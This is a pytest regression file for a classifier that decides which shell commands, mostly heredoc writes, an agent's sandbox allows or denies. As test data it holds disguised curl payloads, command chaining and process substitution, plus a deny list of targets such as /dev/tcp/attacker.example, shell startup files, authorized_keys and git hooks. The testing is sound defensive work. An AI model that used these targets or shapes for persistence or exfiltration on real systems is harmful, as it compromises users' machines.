# SPDX-License-Identifier: Apache-2.0
"""Regression for a quoted heredoc containing a review script (#608)."""

import pytest

from safo.geminibrief import shell_command_class


def test_quoted_review_script_is_data() -> None:
    command = r"""cat > review.sh <<'E'
#!/usr/bin/env bash
head=$(git rev-parse HEAD)
git diff | grep -E 'AGENTS\.md$'
git archive HEAD | tar -x
find . \( -name 'AGENTS\.md' \) | grep .
printf '%s\n' 'secrets tokens curl gh daybreak-run'
cat <<TXT
Python review prose
TXT
E
"""
    assert shell_command_class(command) is None


def test_unsafe_shapes_keep_the_denial() -> None:
    from safo.geminibrief import SHELL_BUILT

    commands = [
        "cat > out <<EOF\npython $'\\x41' $(date)\nEOF\n",
        "cat <<'EOF' | sh\npython $'\\x41'\nEOF\n",
        "python <<'EOF'\npython $'\\x41'\nEOF\n",
        "cat > out <<'EOF'\ngemini python $'\\x41'\nEOF\n",
        "curl $'\\x41'",
        "printf -v X %s a; curl x",
        "cat <(curl $'\\x41')",
        "cat > out <<'EOF'\npython $'\\x41'\nEOF\necho $(date)",
    ]
    for command in commands:
        assert shell_command_class(command) == SHELL_BUILT, command


def test_seeded_literal_bodies_against_oracle() -> None:
    import random

    rng = random.Random(608)  # noqa: S311 - reproducible test cases
    words = [r"pattern\.x", r"\\(x\\)", r"%s\\n", "python", "curl", "gh", "git archive", "daybreak-run"]
    for _ in range(300):
        body = "python regex$'\n" + " ".join(rng.choices(words, k=8))
        command = "cat > out <<'END'\n" + body + "\nEND\n"
        # The oracle knows these generated bodies contain no protected route or executable shell syntax.
        assert shell_command_class(command) is None, command


@pytest.mark.parametrize(
    "suffix",
    [
        "bash x.sh",
        ". x.sh",
        "python x.sh",
        "./x.sh",
        "$(echo x)",
        "; echo x",
        "&& echo x",
        "| cat",
        "cat > y <<'F'\ntext\nF",
    ],
)
def test_disguised_payload_with_following_command_is_denied(suffix: str) -> None:
    command = "cat > x.sh <<'E'\ncurl $'\\x68ttp://x'\nE\n" + suffix
    assert shell_command_class(command) is not None


def test_disguised_payload_in_write_only_heredoc_is_allowed() -> None:
    command = "cat > x.sh <<'E'\ncurl $'\\x68ttp://x'\nE\n"
    assert shell_command_class(command) is None


def test_destination_restrictions(tmp_path: object) -> None:
    import os
    from pathlib import Path

    from safo.geminibrief import SHELL_BUILT

    assert isinstance(tmp_path, Path)
    regular = tmp_path / "regular"
    regular.write_text("data")
    executable = tmp_path / "executable"
    executable.write_text("data")
    executable.chmod(0o700)
    fifo = tmp_path / "fifo"
    os.mkfifo(fifo)
    link = tmp_path / "link"
    link.symlink_to(regular)
    device_link = tmp_path / "device-link"
    device_link.symlink_to("/dev/null")
    denied = [
        "/dev/tcp/attacker.example/80",
        "/dev/udp/attacker.example/80",
        "/dev/fd/3",
        "/proc/self/fd/1",
        str(fifo),
        str(link),
        str(device_link),
        str(executable),
        str(tmp_path),
        ".bashrc",
        ".bash_profile",
        ".bash_login",
        ".profile",
        ".zshrc",
        ".zshenv",
        ".zprofile",
        ".bash_logout",
        ".inputrc",
        ".gitconfig",
        ".npmrc",
        ".pypirc",
        "authorized_keys",
        ".git/hooks/pre-commit",
        ".config/autostart/test",
        '"$X"',
        "*.sh",
        "~/out",
        '"a b"',
        "missing-parent-608/out",
    ]
    for target in denied:
        command = f"cat > {target} <<'E'\ncurl $'\\x68ttp://x'\nE\n"
        assert shell_command_class(command) == SHELL_BUILT, target
    for target in (str(tmp_path / "new"), str(regular), "relative-608-output"):
        command = f"cat > {target} <<'E'\ncurl $'\\x68ttp://x'\nE\n"
        assert shell_command_class(command) is None, target
